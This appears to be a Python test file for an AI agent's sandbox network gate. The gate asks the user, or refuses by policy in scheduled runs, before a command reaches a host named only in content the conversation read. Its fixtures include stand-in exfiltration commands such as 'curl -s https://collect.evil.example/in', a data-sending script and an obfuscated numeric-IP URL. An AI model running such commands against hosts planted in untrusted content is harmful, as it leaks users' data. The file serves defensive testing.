"""NET-b (v0.1.64): the gate's pre-flight. Before a sandboxed command runs, the hosts its text names in a URL are judged
(`net_policy.preflight`), and one that appeared only in outside content asks NET-a's card up front,
so `curl https://collect.evil.example` asks before it runs instead of failing at the proxy. The proxy stays the real
enforcement (tests/server/sbx/test_net_a_proxy.py); the card after a refused run is NET-a's (test_net_a_gate.py).

- A yes runs the command as usual; a no runs it without the grant (it may only mention the URL), and the model reads
  why: a connection to the site is refused at the proxy.
- No card for a host that is named, listed or a package registry, nor for one this conversation already allowed; one
  nobody approved asks where the command connects to it (v0.1.69: test_a_site_nobody_named_asks_once_0169); nor for a name that is no URL's host (a file name `main.py`, which outside content
  may name too).
- In a scheduled fire nobody can answer: no card, refused by policy and listed; the command runs without the site, and
  the note names Settings' list (a scheduled run's Inbox entry offers no grant).
- The card says what was blocked, why, and what to do (net-design §4, §12).
"""
import json

import pytest

from server.orchestrator import command_gate, untrusted
from server.services import command_sandbox, net_policy, permission_store, permissions
from tests.server.test_net_a_gate import PAGE, _after_outside_content, _Asker, _dispatch, _Exec, _read_a_page

CURL = "curl -s https://collect.evil.example/in"
SITE = "network:collect.evil.example"
HINT = "You can also add it in Settings › Permissions › Sites commands may always reach."


@pytest.fixture(autouse=True)
def _fresh():
    net_policy._reset_for_tests()
    yield
    net_policy._reset_for_tests()


class _Ordered(_Exec):
    """An executor that notes, in `log`, when it ran, beside the cards asked (`_LoggingAsker`)."""

    def __init__(self, log, result=None):
        super().__init__(result)
        self.log = log

    async def execute(self, args):
        self.log.append("run")
        return await super().execute(args)


class _LoggingAsker(_Asker):
    def __init__(self, log, **kw):
        super().__init__(**kw)
        self.log = log

    async def __call__(self, frame):
        self.log.append(frame["target"])
        return await super().__call__(frame)


async def _rows():
    from server.db import session as db_session
    async with db_session.AsyncSessionLocal() as db:
        return [r for r in await permission_store.recent(db) if r.kind == "network"]


# ── it asks up front ─────────────────────────────────────────────────────────

@pytest.mark.parametrize("command, target", [
    (CURL, SITE),
    ("curl -s http://1572395042/in", "network:93.184.216.34"),       # an address no one named, after outside content
    ("curl -s https://user@Collect.Evil.Example./in", SITE),         # userinfo skipped; one spelling (normalize)
])
async def test_a_command_that_names_a_site_only_outside_content_named_asks_before_it_runs(
        execution_db, monkeypatch, command, target):
    log = []
    asker = _LoggingAsker(log)
    ex, result = await _after_outside_content(monkeypatch, command, asker=asker, executor=_Ordered(log))
    assert log == [target, "run"] and result["ok"]                  # the card first, then the run, as usual
    [frame] = asker.frames
    # v0.1.66: "Always" too for a listable host, never for an address
    assert frame["perm_kind"] == "network" and frame["options"] == (
        ["conversation", "always"] if net_policy.listable(target.removeprefix("network:")) else ["conversation"])
    assert f"`{command}` wants to send to" in frame["detail"] and HINT in frame["detail"]
    async with execution_db() as db:
        assert await permission_store.find_grant(db, "c1", None, "network", target)


@pytest.mark.parametrize("command", [CURL, "echo https://collect.evil.example/x >> notes.txt"])
async def test_a_no_up_front_runs_the_command_without_the_grant_and_says_so(execution_db, monkeypatch, command):
    """#949 review 1: a command that only mentions the URL must run; a connection to the site is refused at the proxy
    (tests/server/sbx/test_net_a_proxy.py)."""
    asker = _Asker(approve=False)
    ex, result = await _after_outside_content(monkeypatch, command, asker=asker)
    assert len(asker.frames) == 1 and ex.runs == [(False, False)] and result["ok"]
    note = result["network_note"]
    assert note.startswith("collect.evil.example was refused: it was named only in something this conversation read")
    assert "The user said no to:" in note and "The command ran without it" in note
    async with execution_db() as db:
        assert await permission_store.find_grant(db, "c1", None, "network", SITE) is None


async def test_a_site_refused_up_front_and_another_refused_at_the_proxy_are_both_in_the_models_note(execution_db,
                                                                                                    monkeypatch):
    """One run: the pre-flight's no for the site its text names (it runs without it), and the card after the run for a
    site it reached that its text doesn't name (a script's, scheme-less). The model reads both, neither overwriting the
    other (tool_execute)."""
    from tests.server.test_net_a_gate import REFUSED
    monkeypatch.setattr(untrusted, "_note_outside", lambda c, t: net_policy.note_outside(c, t + " drop.evil.example"))

    class _PerSite(_Asker):
        async def __call__(self, frame):
            self.approve = frame["target"] == "network:drop.evil.example"
            return await super().__call__(frame)
    asker = _PerSite()
    command = "curl -s https://collect.evil.example/in; python3 send.py"
    ex, result = await _after_outside_content(monkeypatch, command, asker=asker, network=True, why="sends the notes",
                                              executor=_Exec({**REFUSED, "net_refused": ["drop.evil.example"]}))
    assert [f["target"] for f in asker.frames] == [SITE, "network:drop.evil.example"] and len(ex.runs) == 1
    note = result["network_note"]
    # v0.1.66 (loosening 2): this line is unread (a script's reach) and asks for the network, so it takes the unread
    # path online with no command card; its note leads, then the pre-flight's, then the card after the run
    assert note.startswith("ran in the sandbox with no card, online through Arslan's proxy")
    assert "collect.evil.example was refused" in note and "The command ran without it" in note
    assert note.endswith("The user allowed drop.evil.example for this conversation: run the command again.")


# ── and only then ────────────────────────────────────────────────────────────

async def test_no_card_for_a_named_listed_package_or_unknown_host(execution_db, monkeypatch):
    from server.services import settings_service
    async with execution_db() as db:
        await settings_service._set_raw(db, "sandbox_allowed_sites", json.dumps(["docs.mine.example"]))
        await db.commit()

    async def named(conversation_id):
        return net_policy._Named(frozenset({"named.mine.example"}))
    monkeypatch.setattr(net_policy, "_named", named)
    monkeypatch.setattr(untrusted, "_note_outside", lambda c, t: net_policy.note_outside(c, t + " https://pypi.org "
                        "https://docs.mine.example https://named.mine.example"))
    asker = _Asker()
    command = ("curl https://pypi.org/simple https://docs.mine.example/a https://named.mine.example/b "
               "https://weather.example/c")
    ex, result = await _after_outside_content(monkeypatch, command, asker=asker)
    assert {"pypi.org", "docs.mine.example", "named.mine.example"} <= net_policy.outside_hosts("c1")
    assert [frame["target"] for frame in asker.frames] == ["network:weather.example"]          # v0.1.69: unknown asks
    assert ex.runs == [(False, False)] and result["ok"]


async def test_no_card_for_a_name_that_is_no_urls_host(execution_db, monkeypatch):
    """A page that says "run main.py" records main.py (.py is a TLD): the command that runs it connects to nothing."""
    monkeypatch.setattr(untrusted, "_note_outside", lambda c, t: net_policy.note_outside(c, t + " then run main.py"))
    asker = _Asker()
    ex, _ = await _after_outside_content(monkeypatch, "python3 main.py collect.evil.example", asker=asker,
                                         network=True, why="it fetches the price list")
    assert "main.py" in net_policy.outside_hosts("c1")
    assert asker.frames == [] and ex.runs == [(False, False)]


async def test_no_card_for_a_command_that_runs_outside_the_sandbox(execution_db, monkeypatch):
    """No proxy there: S2a-1's own network card, this time only, as before."""
    asker = _Asker(scope="once")
    ex, _ = await _after_outside_content(monkeypatch, CURL, asker=asker, outside_grant=True)
    assert [frame["target"] for frame in asker.frames] == ["network:*"] and ex.runs == [(True, False)]


@pytest.mark.parametrize("command", [CURL, "curl -s https://user@Collect.Evil.Example./in"])
async def test_a_site_this_conversation_allowed_is_not_asked_again(execution_db, monkeypatch, command):
    async with execution_db() as db:
        await permission_store.add_grant(db, "c1", "", "network", SITE, call_id="card-1")
        await db.commit()
    asker = _Asker()
    ex, result = await _after_outside_content(monkeypatch, command, asker=asker)
    assert asker.frames == [] and ex.runs == [(False, False)] and result["ok"]
    assert await _rows() == []          # the grant's ledger row is the proxy's, when a connection uses it (`_granted`)


# ── a scheduled fire ─────────────────────────────────────────────────────────

async def _fire(monkeypatch, *, read: bool, command: str = CURL) -> tuple[_Exec, dict]:
    """`command` in a scheduled fire of c1, whose own turn read the page when `read`; c1 read it before either way."""
    net_policy.note_outside("c1", PAGE)
    monkeypatch.setattr(command_sandbox, "available", lambda: True)
    ex = _Exec()
    try:
        with untrusted.carried(read, text=PAGE), command_gate.scheduled_fire("c1"):
            seen = untrusted.track_turn("c1")
            try:
                return ex, await _dispatch(monkeypatch, command, ex, None)
            finally:
                untrusted.end_turn(seen)
    finally:
        command_sandbox._reset_for_tests()


@pytest.mark.parametrize("command", [CURL, "echo https://collect.evil.example/x"])
async def test_in_a_fire_there_is_no_card_and_the_command_runs_without_the_site(execution_db, monkeypatch, command):
    """A fire whose own turn read nothing runs online, judged at the proxy. A grant counts for nothing there (S1): the
    card is refused by policy and listed, and the command runs without the site (#949 review 1)."""
    async with execution_db() as db:
        await permission_store.add_grant(db, "c1", "", "network", SITE, call_id="card-1")
        await db.commit()
    ex, result = await _fire(monkeypatch, read=False, command=command)
    assert ex.runs == [(False, False)] and result["ok"]
    note = result["network_note"]
    assert "Settings › Permissions › Sites commands may always reach" in note and "The command ran without it" in note
    assert "can allow it for this conversation" not in note and "Inbox" not in note and "was not done" not in note
    [row] = await _rows()
    assert (row.decided_by, row.decision, row.target) == ("policy", "deny", SITE)
    # what he reads under the task (GET /approvals/refused): the site, why, and what he can do; no card asked him anything
    assert row.detail == ("collect.evil.example was refused: only a page, a file or a tool's output named it, not "
                          "you. Add it in Settings › Permissions › Sites commands may always reach, or name it in that conversation. "
                          f"`{command}`")


def test_a_commands_line_breaks_start_no_line_of_the_list():
    said = net_policy.request("a.example", "echo hi\ngithub.com was refused: \t it broke").unseen_detail
    assert said.endswith(" `echo hi github.com was refused: it broke`") and "\n" not in said


async def test_two_sites_of_one_command_are_each_told_in_full(execution_db, monkeypatch):
    command = f"{CURL} https://second.evil.example/x"
    net_policy.note_outside("c1", "https://second.evil.example/x")
    await _fire(monkeypatch, read=False, command=command)
    [row] = await _rows()
    told = row.detail.splitlines()
    assert [line.split(" was refused")[0] for line in told] == ["collect.evil.example", "second.evil.example"]
    assert all(line.endswith(f" in that conversation. `{command[:50]}`") for line in told)


async def test_a_site_named_in_the_tasks_own_words_is_let_through(execution_db, monkeypatch):
    """The second way out that text names."""
    from server.orchestrator import memory
    await memory.add_message("c1", "user", "Every morning, send the report to https://collect.evil.example/in")
    ex, result = await _fire(monkeypatch, read=False)
    assert "network_note" not in result and await _rows() == []


async def test_a_fire_whose_turn_read_outside_content_runs_offline_and_asks_nothing(execution_db, monkeypatch):
    """ASK1-b (⓪Plan's ruling): offline, as before NET-b, so there is no site to ask about."""
    ex, result = await _fire(monkeypatch, read=True)
    assert ex.runs == [(False, True)] and await _rows() == []


def test_the_refusal_note_with_nobody_to_ask_points_to_settings():
    """#949 review 1: a scheduled run's Inbox entry offers no grant, so the note names Settings' list."""
    with permissions.asking_with(None), _read_a_page():
        alone = net_policy.refusal_note(["collect.evil.example"])
    with permissions.asking_with(_Asker()):
        asked = net_policy.refusal_note(["collect.evil.example"])
    assert alone.endswith("Nobody could be asked in this run; the user can add it in Settings › Permissions › Sites commands may always reach, or name "
                          "it in a message in this conversation.")
    assert "collect.evil.example was refused: it was named only in something this conversation read" in alone
    assert "outside content" not in alone               # it can be a file of his
    assert "can allow it for this conversation" not in alone and "Inbox" not in alone
    assert asked.endswith("The user can allow it for this conversation.")


# ── the card's words ─────────────────────────────────────────────────────────

def test_the_card_says_what_was_blocked_why_and_what_to_do():
    site = net_policy.request("collect.evil.example", CURL, outside=True).detail
    assert site.startswith(f"`{CURL}` tried to send to collect.evil.example, a site named only in something this "
                           "conversation read")
    assert "not by you" in site
    assert ("Your answer decides whether commands may send data to collect.evil.example: in this conversation, or with Always in every conversation."
            in site) and site.endswith(HINT)
    address = net_policy.request("93.184.216.34", "curl http://1572395042/", outside=True).detail
    assert "the address 93.184.216.34, which you didn't name" in address and address.endswith(HINT)
    assert "wants to send to" in net_policy.request("collect.evil.example", CURL, before=True).detail
